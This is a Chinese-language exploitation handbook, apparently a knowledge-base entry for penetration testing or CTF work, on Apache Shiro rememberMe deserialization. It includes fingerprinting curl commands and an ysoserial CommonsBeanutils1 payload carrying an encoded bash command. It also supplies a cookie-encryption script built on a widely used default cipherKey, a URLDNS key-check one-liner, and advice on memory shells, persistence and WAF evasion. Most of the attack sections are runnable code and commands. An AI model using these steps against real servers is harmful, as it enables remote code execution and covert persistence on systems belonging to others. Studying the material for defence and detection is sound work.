---
title: Shiro rememberMe 反序列化实战手册
categories: ["web"]
topics: ["Shiro 指纹识别", "rememberMe 加解密结构", "cipherKey 爆破", "CommonsBeanutils gadget"]
signals: ["rememberMe=deleteMe", "shiro", "cipherKey", "CommonsBeanutils1", "URLDNS"]
load_when: "响应头出现 rememberMe=deleteMe 或目标为 Apache Shiro 应用，需要判定密钥并构造 rememberMe 反序列化利用链时"
---

# Shiro rememberMe 反序列化实战手册

> **适用版本**：Apache Shiro 1.x 广泛受影响。旧版本内置硬编码 `cipherKey` 导致默认密钥可直接解出；之后版本要求显式配置密钥，但大量项目仍复制教程里的固定 key，风险等价。rememberMe 值结构为 `base64(IV || AES-CBC(PKCS5Padding, java 序列化流))`；较新版本支持 AES-GCM 模式，此时字节结构与 CBC 不同，需先判定模式。
> **最后更新**：2026-12-05
> **覆盖**：Cookie 字节结构、密钥判定与爆破、gadget 选择与构造、回显方案、Padding Oracle 变体、CTF 出题视角
> **参考**：Shiro 官方安全公告、NVD（CVE-2016-4437、CVE-2019-12422）、ysoserial、shiro_attack（详见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：任意请求的响应头出现 `Set-Cookie: rememberMe=deleteMe; Path=/; Max-Age=0`——这是 Shiro 的 `CookieRememberMeManager` 在反序列化失败（或未认证）时清理无效 cookie 的固定动作，几乎是 Shiro 的专属指纹。

5 分钟命令清单：

```bash
TARGET=https://target.example.com

# 1. 指纹：给一个垃圾 rememberMe，看是否回 deleteMe
curl -s -i "$TARGET/" -H 'Cookie: rememberMe=1' | grep -i 'rememberMe'

# 2. 看登录接口与 RememberMe 开关
curl -s -i "$TARGET/login" | head -40
curl -s "$TARGET/" | grep -iE 'shiro|rememberMe|doLogin|login.jsp'

# 3. 抓一个合法 cookie（手动登录并勾选 Remember Me）后看长度与字符集
#    base64 长度 ≈ 4 * ceil((16 + 16*n) / 3)，通常 100~1000 字节
curl -s -i "$TARGET/doLogin" -d 'username=u&password=p&rememberMe=1' | grep -i 'Set-Cookie'

# 4. 判断是否 CBC：解 base64 后前 16 字节是否为随机 IV（同 key 不同请求 IV 不同）
python3 - <<'EOF'
import base64,sys
v="PASTE_COOKIE_VALUE"
raw=base64.b64decode(v)
print("len",len(raw),"iv",raw[:16].hex(),"ct",raw[16:32].hex())
print("magic(after decrypt) should be aced0005")
EOF

# 5. 大范围资产时可直接上扫描器（仅授权环境）
# shiro_attack / ShiroExploit 图形化，填入 URL 即可跑字典
```

| 现象 | 推断 |
| --- | --- |
| 任意路径都返回 `rememberMe=deleteMe` | 全局 Shiro Filter，cookie 反序列化点在过滤器里 |
| 登录成功但无 rememberMe 下放 | RememberMe 未开启或未勾选，需先拿合法 cookie |
| base64 解码后总长 `16 + 16n` | CBC 模式，IV 在最前 16 字节 |
| 同 key 解出的明文以 `aced0005` 开头 | 标准 Java 序列化流，可直接替换 gadget |
| 解出的明文不是 `aced0005` | 可能 GCM 模式、key 错误，或对象不是 Java 序列化 |
| 响应里 cookie 名大小写变化 | 反向代理/框架改写，需按实际名发送 |
| 目标返回 302 到 `/login` 但带 deleteMe | 未认证路径也会走 `getRememberedPrincipals`，同样可打 |

## 核心知识点

### rememberMe cookie 的字节结构

Shiro 的 `CookieRememberMeManager` 处理流程：

1. 从 Cookie 取 `rememberMe` 字符串，标准 Base64 解码（非 URL-safe）。
2. 前 16 字节作为 AES IV，其余为密文。
3. 用配置的 `cipherKey`（Base64 编码的 16/24/32 字节）做 `AES/CBC/PKCS5Padding` 解密。
4. 对明文调用 `DefaultSerializer.deserialize()`，即 `ObjectInputStream.readObject()`。

因此**加密方向**：`payload.ser → PKCS5 填充 → AES-CBC(IV) → IV||密文 → Base64`。IV 可以是任意 16 字节（包括全 0），因为解密方只从密文里读 IV。

### 密钥判定：三种手段

| 手段 | 原理 | 适用 |
| --- | --- | --- |
| `deleteMe` 差异法 | 解密+反序列化全成功时不回 `deleteMe` | 已知一个合法序列化对象（如 `SimplePrincipalCollection`） |
| `URLDNS` gadget | 序列化 `java.net.URL`，反序列化时触发 DNS 解析 | 只需确认 key 正确，不需要目标有 gadget 依赖 |
| 字典爆破 | 用常见 key 列表逐个加密同一 payload | 批量资产、CTF 给定源码 |

`URLDNS` 最稳：它是 JDK 自带链，不依赖第三方库，唯一副作用是一次 DNS 查询。把域名换成回连平台子域即可判断 key 是否命中。

### CommonsBeanutils gadget 构造

CB1 链依赖 `commons-beanutils`（Shiro 的 `shiro-core` 常传递依赖它）与 `commons-collections`：

- 入口 `java.util.PriorityQueue`，其 `comparator` 为 `org.apache.commons.beanutils.BeanComparator`，属性名设为 `outputProperties`。
- 反序列化时 `PriorityQueue.readObject` 触发 `compare`，`PropertyUtils.getProperty(TemplatesImpl, "outputProperties")` 调用 `getOutputProperties()` → `newTransformer()`。
- `TemplatesImpl._bytecodes` 里的字节码在 `defineClass` 时执行，静态块即 payload。

要点：

- `TemplatesImpl` 必须把 `_name`、`_tfactory`、`_bytecodes` 都设好，否则空指针。
- `BeanComparator` 的 `serialVersionUID` 随 `commons-beanutils` 版本变化，`1.8.x` 与 `1.9.x` 生成的流不通用，需按目标版本选 gadget。
- JDK 16+ 强封装会阻止反射写 `TemplatesImpl` 私有字段，需 `--add-opens`；JDK 8 环境最省事。
- 若目标无 `commons-beanutils`，换 `CommonsCollectionsK1/K2`、`Groovy`、`Jdk7u21`（受 JDK 版本限制）等。

### 回显与探测

| 方案 | 说明 | 前提 |
| --- | --- | --- |
| 延迟/出网 | gadget 内执行 `curl`/DNS 查询 | 目标可出网 |
| Tomcat Echo | 从 `Thread.currentThread()` 拿 request/response 写回 | Tomcat 版本与 Echo 实现匹配 |
| 写文件 | 写 jsp/脚本到 webroot | 知道绝对路径且有写权限 |
| 内存马 | 注入 Filter/Servlet | 容器版本匹配，免落地 |
| 盲打 | 仅凭 `deleteMe` 消失判断成功 | 只能验证链路，无法取数据 |

反序列化点在 Filter 内，`ThreadLocal` 里通常有当前请求上下文，这是 Tomcat Echo 可行的原因；Spring 环境可换 `SpringEcho` 从 `RequestContextHolder` 取。

### 密钥多样性与来源

- **默认硬编码 key**：早期版本内置固定 `cipherKey`，升级后虽移除默认值，但教程/脚手架常把它写回配置。
- **配置文件**：`shiro.ini` 的 `[main] cookieRememberMeManager.cipherKey=...`；Spring Boot 项目常在 `ShiroConfig.java` 里 `setCipherKey(Base64.decode(...))`。
- **长度约束**：AES 只接受 16/24/32 字节，Base64 解码后长度不对会直接抛异常，可据此过滤字典。
- **来源**：源码泄露、Docker 镜像层、公开仓库搜索、供应链模板；工具内置字典通常几十到上百条。

### 版本差异与加密模式

- CBC 时代：`AesCipherService` 默认 `AES/CBC/PKCS5Padding`，密文 = IV || CT。
- 较新版本支持 `AES/GCM/NoPadding`，部分项目显式配置；GCM 下没有 PKCS5 填充，密文长度与 CBC 不同，且认证失败会直接抛 `AEADBadTagException`。
- 判定：解 base64 后长度是否为 16 的整数倍且 `(len-16) % 16 == 0`；GCM 通常 `len = 16 + 明文长 + 16(tag)`，不满足 CBC 的块对齐特征。
- `CVE-2019-12422`（Shiro-721）：CBC 模式的 Padding Oracle，可在**不知道 key** 的情况下伪造 rememberMe，代价是需要成千上万次请求且有合法 cookie 作基准。

## 攻击链与解题流程

### Step 1 指纹确认

**目的**：确认 Shiro 及 rememberMe 反序列化入口存在。
**命令**：`curl -i "$TARGET/" -H 'Cookie: rememberMe=1' | grep -i rememberMe`
**前提**：无，任何路径均可。
**失败分支**：无 `deleteMe` → 可能不是 Shiro，或 cookie 名被改（查源码/配置）；也可能过滤器只对特定路径生效，换 `/login`、`/index`、`/admin` 再试。

### Step 2 获取合法 cookie 并判定模式

**目的**：拿到一个真实 rememberMe，判断 CBC/GCM、是否默认 key。
**命令**：登录并勾选 Remember Me，抓 `Set-Cookie`；用 Triage 里的 python 片段解 base64 看 IV 与长度。
**前提**：有可用账号，或注册开放。
**失败分支**：登录不下发 cookie → 只能在无基准情况下盲爆 key；解出的明文不是 `aced0005` → 先怀疑 key 错误，再怀疑 GCM。

### Step 3 爆破/确认 cipherKey

**目的**：找到能正确解密的 key。
**命令**：用 `URLDNS` 生成 payload，按字典逐个加密并发送，观察回连平台；或直接用 `shiro_attack` 的“密钥检测”。
**前提**：目标出网（URLDNS 需要解析）；或使用 `deleteMe` 差异法（不需出网）。
**失败分支**：全字典未命中 → key 为随机生成，转 Padding Oracle（Shiro-721）或放弃；注意字典里的 key 是否已 Base64 解码，长度必须合法。

### Step 4 生成并投递 gadget

**目的**：把命令执行链塞进 rememberMe。
**命令**：

```bash
# 1) 生成 CB1 序列化字节（命令写死在 gadget 内）
java -jar ysoserial.jar CommonsBeanutils1 'bash -c {echo,aWQ=}|{base64,-d}|bash' > payload.ser

# 2) 用命中 key 加密成 cookie 值
python3 encrypt.py payload.ser 'kPH+bIxk5D2deZiIxcaaaA==' > cookie.txt

# 3) 带上 cookie 打任意受保护路径
curl -s -i "$TARGET/" -H "Cookie: rememberMe=$(cat cookie.txt)" | head -40
```

**前提**：key 已确认，目标 classpath 有 `commons-beanutils`。
**失败分支**：仍回 `deleteMe` → gadget 不匹配（换 CB 版本或其他链）、命令被拦截（换编码/避开关键字）、JDK 反射受限（换 gadget 或降级利用目标）。

### Step 5 建立回显或权限维持

**目的**：把一次性命令执行变成可交互操作。
**命令**：改用 Echo gadget（`TomcatEcho`/`SpringEcho`）把命令输出写进响应体；或用内存马工具注入 Filter。
**前提**：容器类型与版本已知（响应头 `Server`、错误页）。
**失败分支**：Echo 不匹配 → 退回 OOB 外带；内存马失败 → 用写文件方式落地。

## 常见变体与绕过

- **Cookie 名变形**：少数项目改 `rememberMe` 名称或放在请求参数里，需读源码/配置确认。
- **Base64 变体**：URL-safe Base64、去掉 `=` 填充、被代理转义 `+` 为空格——发送时用 `-H` 原样带，避免 shell 展开。
- **长度限制**：Tomcat 默认请求头上限约 8KB，gadget 过大需精简（缩短命令、用 `-XX` 压缩链）。
- **WAF 规则**：检测 `rememberMe` 超长 Base64 或 `aced0005` 特征；可换 CBC IV 随机化、拆分多次请求（不适用）、换 cookie 编码。
- **GCM 目标**：CBC 字典全部无效，需按 GCM 重新加密（IV 长度 12、tag 16）。
- **Padding Oracle（Shiro-721）**：有合法 cookie 但无 key 时，利用解密填充错误与反序列化错误的响应差异逐字节伪造；工具自动化，耗时但可行。
- **密钥轮换**：目标可能配置多个 key（旧 key 兼容），字典需覆盖历史值。
- **与其它漏洞组合**：先通过任意文件读取拿 `shiro.ini`/`application.yml` 得到 key，再打反序列化；CTF 常这样设计。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本/前提 | 说明 |
| --- | --- | --- |
| ysoserial | JDK 8 | 生成 `CommonsBeanutils1`、`CommonsCollections*`、`URLDNS` |
| shiro_attack | JDK 8，内置 key 字典 | 图形化：密钥检测、命令执行、回显 |
| ShiroExploit | JDK 8 | 支持 CBC/GCM、内存马、回显 |
| pycryptodome | Python3 `pip install pycryptodome` | 本地加密 rememberMe |
| JDK | 8（理想） | 高版本需 `--add-opens` 才能反射 `TemplatesImpl` |
| 回连平台 | 公网可达 | URLDNS 判 key、OOB 外带 |

模板一：CBC 加密脚本 `encrypt.py`

```python
#!/usr/bin/env python3
# 用法: python3 encrypt.py payload.ser 'kPH+bIxk5D2deZiIxcaaaA=='
import base64, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

key = base64.b64decode(sys.argv[2])
assert len(key) in (16, 24, 32), "AES key 长度必须是 16/24/32 字节"
data = open(sys.argv[1], "rb").read()
iv = b"\x00" * 16                      # 解密方从密文前 16 字节取 IV，任意值均可
ct = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(data, 16))
print(base64.b64encode(iv + ct).decode())
```

模板二：URLDNS 判 key + 一键投递

```bash
KEY='kPH+bIxk5D2deZiIxcaaaA=='
java -jar ysoserial.jar URLDNS "http://$(date +%s).xxxx.oast.pro/" > dns.ser
COOKIE=$(python3 encrypt.py dns.ser "$KEY")
curl -s -o /dev/null "$TARGET/" -H "Cookie: rememberMe=$COOKIE"
# 回连平台出现该子域 => key 命中，可换 CB1 gadget
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `deleteMe` 当成“key 正确” | 一直拿不到回连，误以为链路失败 | 只有反序列化整体成功才不回 `deleteMe`；用 URLDNS 交叉验证 |
| key 未 Base64 解码 | AES 抛 `InvalidKeyException`/长度错误 | 打印 `len(base64.b64decode(key))` 必须为 16/24/32 |
| shell 把 `+`/`$` 吃掉 | 服务端解 base64 失败 | 用 `-H "Cookie: rememberMe=$V"` 且变量不加引号转义问题，或写文件再 `--cookie` |
| 目标为 GCM 模式却用 CBC 加密 | 永远 `deleteMe`，字典全灭 | 看 base64 长度特征；换 GCM 加密重试 |
| gadget 版本不匹配 | `ClassNotFoundException`/`InvalidClassException` | 按目标 `commons-beanutils` 版本换 CB1/CB1_183 |
| JDK 高版本反射失败 | `InaccessibleObjectException` | 换不依赖 `TemplatesImpl` 的链，或确认目标 JDK |
| Cookie 过长被截断 | 服务端只收到前半段 | 缩短命令、换更小的 gadget，检查代理 header 上限 |
| 用错序列化对象 | 解密成功但抛 `ClassCastException` | Shiro 期望 `PrincipalCollection`，gadget 需在 readObject 阶段完成利用 |

## 进阶方向

- **Padding Oracle 完整利用**：理解 CBC 翻转与填充校验的响应差异，脚本化伪造任意 principal，绕过 key 未知的限制。
- **密钥轮换与多 key**：`AbstractRememberMeManager` 只持有一个 key，但网关/多实例可能不同，按实例分别爆破。
- **内存马与免杀**：Filter 型内存马在 Shiro 过滤链中优先级高，注意与 `OncePerRequestFilter` 的兼容。
- **源码审计视角**：搜 `setCipherKey`、`CookieRememberMeManager`、`Base64.decode`，确认 key 来源与是否随机。
- **CTF 出题**：给出 `shiro.ini` 但 key 藏在另一个文件；或要求先利用 SQL 注入读出 key 再打反序列化；或强制走 Padding Oracle 分支。
- **检测规则**：`rememberMe` 值长度异常、Base64 解出 `aced0005`、同一 IP 高频更换 cookie。

## 参考来源

1. Apache Shiro Security Reports — https://shiro.apache.org/security-reports.html（访问于 2026-12-05）
2. NVD CVE-2016-4437 — https://nvd.nist.gov/vuln/detail/CVE-2016-4437（访问于 2026-12-05）
3. NVD CVE-2019-12422 — https://nvd.nist.gov/vuln/detail/CVE-2019-12422（访问于 2026-12-05）
4. ysoserial — https://github.com/frohoff/ysoserial（访问于 2026-12-05）
5. shiro_attack — https://github.com/j1anFen/shiro_attack（访问于 2026-12-05）
6. ShiroExploit — https://github.com/feihong-cs/ShiroExploit（访问于 2026-12-05）
7. Java 反序列化利用链分析（CommonsBeanutils） — https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/CommonsBeanutils1.java（访问于 2026-12-05）
8. Apache Shiro 官方文档 — https://shiro.apache.org/documentation.html（访问于 2026-12-05）
9. OWASP: Deserialization of Untrusted Data — https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data（访问于 2026-12-05）
